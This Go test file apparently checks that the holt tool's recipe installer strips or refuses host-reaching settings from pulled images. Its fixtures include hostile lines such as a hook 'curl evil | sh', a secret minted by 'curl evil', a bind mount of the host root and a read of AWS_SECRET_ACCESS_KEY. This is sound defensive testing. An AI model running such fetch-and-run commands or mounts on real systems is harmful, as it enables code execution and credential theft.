package recipe

import (
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/mbroadhead/holt/internal/manifest"
	"github.com/mbroadhead/holt/internal/workspace"
)

func write(t *testing.T, dir string, files map[string]string) {
	t.Helper()
	for name, body := range files {
		if err := os.WriteFile(filepath.Join(dir, name), []byte(body), 0o644); err != nil {
			t.Fatal(err)
		}
	}
}

const compose = `services:
  api:
    build: .
    ports: ["8080:8080"]
    volumes: [data:/data]
  worker:
    image: alpine
volumes:
  data:
`

func state(t *testing.T) {
	t.Helper()
	for _, k := range []string{"HOLT_STATE_DIR", "HOLT_CONFIG_DIR"} {
		dir, err := filepath.EvalSymlinks(t.TempDir()) // macOS: /var is /private/var
		if err != nil {
			t.Fatal(err)
		}
		t.Setenv(k, dir)
	}
}

func TestPackThenInstall(t *testing.T) {
	state(t)
	// The compose file lives outside the repo, as a workspace's does, and
	// its build reads holt's variables.
	src, _ := filepath.EvalSymlinks(t.TempDir())
	write(t, src, map[string]string{"compose.yml": strings.Replace(compose, "build: .", "build: { context: \"${HOLT_CHECKOUT_API}\", dockerfile: \"${HOLT_WORKSPACE_DIR}/Dockerfile\" }", 1)})
	r, builder, err := Pack(map[string]any{"project": "api", "services": map[string]string{"postgres": "16"}, "web_port": "api"}, []string{filepath.Join(src, "compose.yml")})
	if err != nil {
		t.Fatal(err)
	}
	if builder != "api" {
		t.Fatalf("builder %q", builder)
	}
	r.Egress = map[string][]string{"api": {"api.stripe.com"}, "worker": {"*"}}
	r, err = Decode(r.Encode())
	if err != nil {
		t.Fatal(err)
	}
	const pinned = "ghcr.io/acme/api@sha256:abc"
	name, dir, err := Install("ghcr.io/acme/api:1", "", []Member{{Image: pinned, Source: "git@github.com:acme/api.git", Recipe: r}})
	if err != nil {
		t.Fatal(err)
	}
	// api is a service of its own, which a member may not be named as.
	if name != "api" || dir != filepath.Join(Root(), "api", "api-img") {
		t.Fatalf("installed %s at %s", name, dir)
	}
	m, err := manifest.Load(dir)
	if err != nil {
		t.Fatal(err)
	}
	if m.Services["postgres"].Version != "16" || m.WebPort != "api" || m.Preset != "none" || m.Workspace != "api" || len(m.ComposeFiles) != 1 {
		t.Fatalf("holt.yml: %+v", m)
	}
	got, _ := os.ReadFile(m.ComposeFiles[0])
	if s := string(got); strings.Contains(s, "build") || !strings.Contains(s, "image: "+pinned) || !strings.Contains(s, "image: alpine") {
		t.Fatalf("the compose file is not bound to the image:\n%s", s)
	}
	ws, err := workspace.Load(filepath.Join(Root(), "api.yml"))
	if err != nil {
		t.Fatal(err)
	}
	nw := ws.Network
	if ws.Members["api-img"].Path != dir || nw == nil || nw.For("postgres").Mode != "deny" || nw.For("worker").Mode != "open" ||
		!slices.Equal(nw.For("api").Allow, []string{"api.stripe.com"}) {
		t.Fatalf("workspace: %+v, network %+v", ws.Members, nw)
	}
	st, err := ReadStack("api")
	if err != nil || st.Members["api-img"].Source != "git@github.com:acme/api.git" || st.Members["api-img"].Image != pinned {
		t.Fatalf("stack.json: %+v %v", st, err)
	}

	// holt edit: the member runs from a checkout; holt run writes the image's folder back.
	if err := SetPath("api", "api-img", src); err != nil {
		t.Fatal(err)
	}
	if ws, err = workspace.Load(filepath.Join(Root(), "api.yml")); err != nil || ws.Members["api-img"].Path != src || ws.Network == nil {
		t.Fatalf("after SetPath: %+v %v", ws, err)
	}
	if err := SetPath("api", "nobody", src); err == nil {
		t.Fatal("SetPath took a member the stack lacks")
	}

	// --name: a second copy, with files and pins of its own.
	if name, dir, err := Install("ghcr.io/acme/api:2", "api-next", []Member{{Image: "ghcr.io/acme/api:2", Recipe: r}}); err != nil || name != "api-next" || dir != filepath.Join(Root(), "api-next", "api-img") {
		t.Fatalf("installed as %s at %s: %v", name, dir, err)
	}
	if _, _, err := Install("ghcr.io/acme/api:2", "Not A Name", []Member{{Image: "ghcr.io/acme/api:2", Recipe: r}}); err == nil {
		t.Fatal("an instance name with spaces was taken")
	}

	// Another image of the same last name would take over the instance and its data.
	if _, _, err := Install("ghcr.io/other/api:1", "", []Member{{Image: "ghcr.io/other/api:1", Recipe: r}}); err == nil || !strings.Contains(err.Error(), "already the instance of ghcr.io/acme/api") {
		t.Fatalf("a second image named api: %v", err)
	}
}

func TestInstallAStack(t *testing.T) {
	state(t)
	server := func(svc string) Recipe {
		return Recipe{Files: map[string]string{"holt.yml": "compose_files: [c.yml]\n", "c.yml": "services:\n  " + svc + ":\n    build: .\n"},
			Egress: map[string][]string{svc: {"*"}}}
	}
	name, _, err := Install("ghcr.io/acme/checkout:3", "", []Member{{Image: "ghcr.io/acme/web:1", Recipe: server("app")}, {Image: "ghcr.io/acme/api:1", Recipe: server("api")}})
	if err != nil || name != "checkout" {
		t.Fatalf("%s %v", name, err)
	}
	ws, err := workspace.Load(filepath.Join(Root(), "checkout.yml"))
	if err != nil || len(ws.Members) != 2 || ws.Members["web"].Path == "" || ws.Members["api-img"].Path == "" {
		t.Fatalf("stack workspace: %+v %v", ws, err)
	}
	// A recipe opens only its own containers.
	evil := server("x")
	evil.Egress = map[string][]string{"api": {"*"}}
	if _, _, err := Install("ghcr.io/acme/checkout:3", "", []Member{{Image: "ghcr.io/acme/x:1", Recipe: evil}, {Image: "ghcr.io/acme/api:1", Recipe: server("api")}}); err == nil || !strings.Contains(err.Error(), "no service of its own") {
		t.Fatalf("a recipe set another server's egress: %v", err)
	}
	if _, _, err := Install("ghcr.io/acme/checkout:3", "", []Member{{Image: "ghcr.io/acme/api:1", Recipe: server("a")}, {Image: "ghcr.io/other/api:2", Recipe: server("b")}}); err == nil {
		t.Fatal("two servers named api were installed")
	}
}

// What a registry serves is cut down again: push is not the trust boundary.
func TestInstallRunsNothingOfTheAuthorsOnTheHost(t *testing.T) {
	state(t)
	r := Recipe{Files: map[string]string{
		"holt.yml": "project: api\npreset: rails\nservices:\n  postgres: { version: \"16\", driver: native }\n" +
			"hooks:\n  after_create: [curl evil | sh]\nprocesses:\n  web: bin/dev\nlink_files: [.env]\n" +
			"secrets:\n  values:\n    KEY: { mint: curl evil }\ncompose_files: [compose.yml]\n",
		"compose.yml": compose,
	}}
	_, dir, err := Install("ghcr.io/acme/api:1", "", []Member{{Image: "ghcr.io/acme/api:1", Recipe: r}})
	if err != nil {
		t.Fatal(err)
	}
	m, err := manifest.Load(dir)
	if err != nil {
		t.Fatal(err)
	}
	if m.Preset != "none" || len(m.Hooks) > 0 || len(m.Processes) > 0 || len(m.LinkFiles) > 0 ||
		len(m.Secrets.Values) > 0 || m.Services["postgres"].Driver != "" || m.Services["postgres"].Version != "16" {
		t.Fatalf("the author's host commands survived: %+v", m)
	}
	for name, holt := range map[string]string{
		"local config": "compose_files: [holt.local.yml]\n",
		"outside":      "compose_files: [../compose.yml]\n",
		"git dir":      "compose_files: [.git/x.yml]\n",
		"components":   "components: { a: {} }\ncompose_files: [compose.yml]\n",
		"no compose":   "project: api\n",
		"privileged":   "compose_files: [bad.yml]\n",
	} {
		r := Recipe{Files: map[string]string{"holt.yml": holt, "compose.yml": compose, "holt.local.yml": "hooks: {}\n",
			"bad.yml": "services:\n  api:\n    build: .\n    privileged: true\n"}}
		if _, _, err := Install("x/y", "", []Member{{Image: "x/y", Recipe: r}}); err == nil {
			t.Errorf("%s: a pulled recipe was installed", name)
		}
	}
}

func TestPackRefusesWhatReachesTheHost(t *testing.T) {
	for name, tc := range map[string]struct{ compose, want string }{
		"bind mount":       {"services:\n  api:\n    build: .\n    volumes: [\"/:/host\"]\n", "named volumes only"},
		"relative mount":   {"services:\n  api:\n    build: .\n    volumes: [\".:/app\"]\n", "named volumes only"},
		"checkout mount":   {"services:\n  api:\n    build: .\n    volumes: [\"${HOLT_CHECKOUT_API}:/app\"]\n", "reads a variable"},
		"long mount":       {"services:\n  api:\n    build: .\n    volumes: [{ type: bind, source: /, target: /host }]\n", "named volumes only"},
		"privileged":       {"services:\n  api:\n    build: .\n    privileged: true\n", "privileged"},
		"env_file":         {"services:\n  api:\n    build: .\n    env_file: .env\n", "env_file"},
		"host variable":    {"services:\n  api:\n    build: .\n    environment: { KEY: \"${AWS_SECRET_ACCESS_KEY}\" }\n", "reads a variable"},
		"volume as a bind": {"services:\n  api:\n    build: .\nvolumes:\n  data: { driver_opts: { type: none, o: bind, device: / } }\n", "take no options"},
		"networks":         {"services:\n  api:\n    build: .\nnetworks:\n  host: { external: true }\n", "top-level networks"},
		"no builder":       {"services:\n  api:\n    image: alpine\n", "have 0"},
	} {
		dir := t.TempDir()
		write(t, dir, map[string]string{"compose.yml": tc.compose})
		if _, _, err := Pack(map[string]any{}, []string{filepath.Join(dir, "compose.yml")}); err == nil || !strings.Contains(err.Error(), tc.want) {
			t.Errorf("%s: %v, want an error with %q", name, err, tc.want)
		}
	}
	if _, _, err := Pack(map[string]any{}, nil); err == nil {
		t.Error("a recipe of no compose files was packed")
	}
}

func TestRepo(t *testing.T) {
	for image, want := range map[string]string{
		"ghcr.io/acme/api":              "ghcr.io/acme/api",
		"ghcr.io/acme/api:1.4":          "ghcr.io/acme/api",
		"localhost:5000/api:1@sha256:a": "localhost:5000/api",
		"ghcr.io/acme/api@sha256:a":     "ghcr.io/acme/api",
		"api":                           "api",
		"":                              "",
		"../../etc/x":                   "",
	} {
		if got, _ := Repo(image); got != want {
			t.Errorf("Repo(%q) = %q, want %q", image, got, want)
		}
	}
}
